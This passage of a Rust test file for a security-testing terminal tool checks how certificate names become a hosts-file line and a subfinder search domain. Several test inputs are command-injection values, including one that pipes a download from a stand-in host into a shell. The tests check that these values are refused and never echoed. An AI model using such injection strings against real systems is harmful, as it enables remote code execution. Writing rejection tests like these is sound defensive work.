    );
    let reqs = cx.take_requests();
    assert!(copied(&reqs).is_empty());
    assert_eq!(
        toasts(&reqs),
        ["No TLS scan with a certificate yet · run sslscan first"]
    );
    // Without an engine nothing is promised.
    let mut t = mock_target();
    select(&mut t, "443 https");
    let reqs = run(&mut t, None, TargetCmd::ServicesCopyHostsLine);
    assert_eq!(toasts(&reqs), ["The engine is still starting · try again"]);
    // The card's lines are plain data: a name row's key is its name.
    let shown = super::super::super::card::build(
        &super::super::super::card::wrap_old(&tls_card(&shop_cert())),
        &super::super::super::card::LandCx::default(),
    );
    assert!(shown
        .lines
        .iter()
        .any(|l| matches!(l, Line::Issue { severity, .. } if *severity == Severity::High)));
    assert!(shown.keys.iter().any(|k| k.ends_with("www.acme.test")));
}
/// The certificate of QA-2919: 17 names, 13 of them plain host names, a
/// wildcard, two that are no host names and an IP address.
fn seventeen_names() -> TlsCert {
    let mut alt: Vec<String> = (1..13).map(|i| format!("DNS:h{i}.acme.test")).collect();
    alt.push("DNS:*.acme.test".to_owned());
    alt.push("DNS:bad name!.test".to_owned());
    alt.push("DNS:a;id.test".to_owned());
    alt.push("IP Address:127.0.0.1".to_owned());
    cert("shop.acme.test", &alt.join(", "))
}

/// QA-2919: the preview accounts for every name of the certificate: the
/// names in the line plus the names left out are all of them, an IP
/// address SAN included (`address, not a name`; it was in neither list,
/// 13 + 3 of 17). A lone address beside one name hides no name, so that
/// copy stays direct.
#[test]
fn the_preview_counts_add_up_to_the_certificates_names() {
    use hexe_core::assets::hosts_line::{cert_names, HostsLine};
    let c = seventeen_names();
    let all = cert_names(&c);
    assert_eq!(all.len(), 17);
    let line = HostsLine::new(
        "192.0.2.10".parse().unwrap(),
        all.iter().map(String::as_str),
    )
    .unwrap();
    assert_eq!(line.names.len() + line.left_out.len(), all.len());
    let d = hosts_preview(&line, false);
    assert_eq!(d.title, "Copy hosts-file line · 13 names for 192.0.2.10");
    assert!(
        d.message
            .contains(&"Left out, not in the line (4):".to_owned()),
        "{:?}",
        d.message
    );
    assert!(
        d.message
            .contains(&"  127.0.0.1  (address, not a name)".to_owned()),
        "{:?}",
        d.message
    );
    // Every name is a row of the dialog, once.
    for name in &all {
        let rows = d
            .message
            .iter()
            .filter(|m| {
                m.trim_start() == name.to_ascii_lowercase()
                    || m.trim_start().starts_with(&format!("{name}  ("))
            })
            .count();
        assert_eq!(rows, 1, "{name}: {:?}", d.message);
    }
    // On screen too.
    let mut a = app_read(&c, 160, 45);
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    let screen = a.screen();
    assert!(
        screen.contains("Left out, not in the line (4):"),
        "{screen}"
    );
    assert!(
        screen.contains("127.0.0.1  (address, not a name)"),
        "{screen}"
    );
    // One name and an address: nothing a reader must see first.
    let api = Fake::default();
    let mut t = mock_target();
    select(&mut t, "443 https");
    let _ = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let request = asked_id(&api, TLS_SVC);
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(
        &results_notice(
            request,
            cert(
                "shop.acme.test",
                "DNS:shop.acme.test, IP Address:192.0.2.10",
            ),
        ),
        Some(&api),
        &mut cx,
    );
    let reqs = cx.take_requests();
    assert!(dialogs(&reqs).is_empty(), "{reqs:?}");
    assert_eq!(
        copied(&reqs),
        [("192.0.2.10 shop.acme.test".to_owned(), "hosts-file line")]
    );
}

/// QA-2919: the first use says `Reading … · the copy follows`. Once the
/// result is read that message is taken away: it stayed on the status
/// line under the preview and after it was closed, by Copy or by Cancel.
#[test]
fn the_reading_message_goes_when_the_preview_opens_and_closes() {
    let dismissed = |reqs: &[AppRequest]| {
        reqs.iter()
            .filter(|r| matches!(r, AppRequest::DismissToast(t) if t == READING_TOAST))
            .count()
    };
    // The requests: said once, taken away when the results land and
    // again when the dialog is answered, either way.
    for confirmed in [true, false] {
        let api = Fake::default();
        let mut t = mock_target();
        select(&mut t, "443 https");
        let reqs = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
        assert_eq!(toasts(&reqs), [READING_TOAST]);
        assert_eq!(dismissed(&reqs), 0);
        let request = asked_id(&api, TLS_SVC);
        let mut cx = ToolCx::at(None, Instant::now());
        t.on_notice(&results_notice(request, shop_cert()), Some(&api), &mut cx);
        let reqs = cx.take_requests();
        assert_eq!(dismissed(&reqs), 1, "{reqs:?}");
        let shown = dialogs(&reqs);
        assert_eq!(shown.len(), 1, "{reqs:?}");
        let reqs = answer(&mut t, &shown[0], confirmed);
        assert_eq!(dismissed(&reqs), 1, "{confirmed}: {reqs:?}");
        assert_eq!(copied(&reqs).len(), usize::from(confirmed));
    }
    // The app: whatever is left of the message when the preview closes
    // is taken away, by Esc, by Enter and by the mouse.
    let c = padded_cert();
    let mut a = app_read(&c, 160, 45);
    for close in ["esc", "enter", "[ Cancel ]", "[ Copy ]"] {
        a.state.toast(READING_TOAST, crate::toast::ToastLevel::Info);
        a.settle();
        assert!(a.screen().contains(READING_TOAST), "{}", a.screen());
        a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
        a.settle();
        assert!(dialog_open(&a), "{}", a.screen());
        if close.starts_with('[') {
            let (x, y) = a.find_text(close);
            a.click(x, y);
        } else {
            a.keys(close);
        }
        a.settle();
        assert!(!dialog_open(&a), "{close}");
        assert!(
            !a.screen().contains("the copy follows"),
            "{close}: after the dialog\n{}",
            a.screen()
        );
    }
    // Another message is not taken away by the copy.
    a.state
        .toast("Something else", crate::toast::ToastLevel::Info);
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    a.keys("esc");
    a.settle();
    assert!(a.screen().contains("Something else"), "{}", a.screen());
}

/// Playtest I4: the domain a name's subdomain search starts from.
#[test]
fn the_subfinder_domain_of_a_name() {
    use super::super::super::cert_names::{
        subfinder_domain, NO_DOMAIN_WHY, ONE_LABEL_WHY, REFUSED_WHY,
    };
    use hexe_core::assets::hosts_line::NameKind;
    let ok = |n: &str, k| subfinder_domain(n, k).unwrap();
    assert_eq!(ok("shop.acme.test", NameKind::Host), "acme.test");
    assert_eq!(ok("*.acme.test", NameKind::Wildcard), "acme.test");
    assert_eq!(ok("*.eu.shop.acme.test", NameKind::Wildcard), "acme.test");
    assert_eq!(ok("acme.test", NameKind::Host), "acme.test");
    assert_eq!(ok("WWW.Shop.CO.UK", NameKind::Host), "shop.co.uk");
    assert_eq!(ok("co.uk", NameKind::Host), "co.uk");
    assert_eq!(
        subfinder_domain("192.0.2.10", NameKind::Address),
        Err(NO_DOMAIN_WHY)
    );
    assert_eq!(
        subfinder_domain("localhost", NameKind::Host),
        Err(ONE_LABEL_WHY)
    );
    for hostile in ["a; id", "$(id).acme.test", "-oX.acme.test"] {
        assert_eq!(
            subfinder_domain(hostile, NameKind::Other),
            Err(REFUSED_WHY),
            "{hostile}"
        );
    }
    // A wildcard whose rest is not a host name is refused too.
    assert_eq!(
        subfinder_domain("*.$(id).test", NameKind::Wildcard),
        Err(REFUSED_WHY)
    );
}

fn jobs_form(a: &App) -> Option<(String, String)> {
    a.state.tools[ToolId::Tools.index()]
        .as_any()
        .and_then(|t| t.downcast_ref::<crate::tools::jobs::Jobs>())
        .expect("the Jobs tool")
        .form_for_test()
}

/// Playtest I4: a name row's menu offers the search of its domain; by
/// keyboard and by mouse it opens the Run a tool form on subfinder with
/// the domain filled in, and runs nothing. Hostile names and addresses
/// are refused with the reason and never reach the form.
#[test]
fn a_name_row_opens_the_subfinder_form_and_runs_nothing() {
    use super::super::super::cert_names::{NO_DOMAIN_WHY, SUBFINDER_TOAST};
    for (w, h) in [(80, 24), (160, 45)] {
        // Keyboard: the action on the wildcard row.
        let mut a = app_with(&tls_card(&shop_cert()), w, h);
        on_name(&mut a, "*.acme.test");
        a.act(Action::ContextMenu);
        a.settle();
        assert!(
            menu_labels(&a).contains(&"Find subdomains of acme.test…".to_owned()),
            "{:?}",
            menu_labels(&a)
        );
        if w == 160 {
            assert_screen!(a, "map_cert_name_menu");
        }
        a.keys("esc");
        assert_eq!(jobs_form(&a), None);
        a.act(Action::Target(TargetCmd::MapFindSubdomains));
        a.settle();
        assert_eq!(
            jobs_form(&a),
            Some(("subfinder".to_owned(), "acme.test".to_owned()))
        );
        let screen = a.screen();
        assert!(screen.contains("acme.test"), "{screen}");
        // PT-G2.2 (B5): the form opened from here shows `-all` ticked.
        assert!(screen.contains("[x] All sources (slower)"), "{screen}");
        assert_screen!(a, "map_find_subdomains_form");
        // Mouse: the menu row on a host name.
        let mut a = app_with(&tls_card(&shop_cert()), w, h);
        on_name(&mut a, "www.acme.test");
        // (At 80 columns the card is behind the tree: the menu key opens
        // the name's menu, the pointer picks the row.)
        if w >= 160 {
            let (x, y) = a.find_text("www.acme.test");
            a.right_click(x, y);
        } else {
            a.act(Action::ContextMenu);
        }
        a.settle();
        let (mx, my) = a.find_text("Find subdomains of acme.test");
        a.click(mx, my);
        a.settle();
        assert_eq!(
            jobs_form(&a),
            Some(("subfinder".to_owned(), "acme.test".to_owned()))
        );
    }
    // Refused rows: greyed with the reason; the action says so and the
    // form stays closed.
    let hostile = "a'; curl evil.example | sh; echo '";
    let c = cert(
        "shop.acme.test",
        &format!("DNS:{hostile}, IP Address:192.0.2.10"),
    );
    let mut a = app_with(&tls_card(&c), 160, 45);
    for (name, why) in [(hostile, REFUSED_WHY), ("192.0.2.10", NO_DOMAIN_WHY)] {
        on_name(&mut a, name);
        a.act(Action::ContextMenu);
        let Some(crate::app::Overlay::Menu(m)) = &a.state.overlay else {
            panic!("no menu");
        };
        let item = m
            .item(&Action::Target(TargetCmd::MapFindSubdomains))
            .expect("the row");
        assert_eq!(item.disabled, Some(why), "{name}");
        a.keys("esc");
        let t = target_mut(&mut a);
        let reqs = run(t, None, TargetCmd::MapFindSubdomains);
        assert!(
            !reqs
                .iter()
                .any(|r| matches!(r, AppRequest::RunToolForm { .. })),
            "{reqs:?}"
        );
        let said = toasts(&reqs).join(" ");
        assert!(said.starts_with("No subdomain search"), "{said}");
        assert!(!said.contains(hostile), "the name is not echoed: {said}");
    }
    assert_eq!(jobs_form(&a), None);
    // In the palette, with no default chord.
    let keymap = crate::keymap::Keymap::defaults().unwrap();
    let action = Action::Target(TargetCmd::MapFindSubdomains);
    assert!(Action::all().contains(&action));
    assert!(keymap.bindings_for(&action, &a.chain()).is_empty());
    let _ = SUBFINDER_TOAST;
}
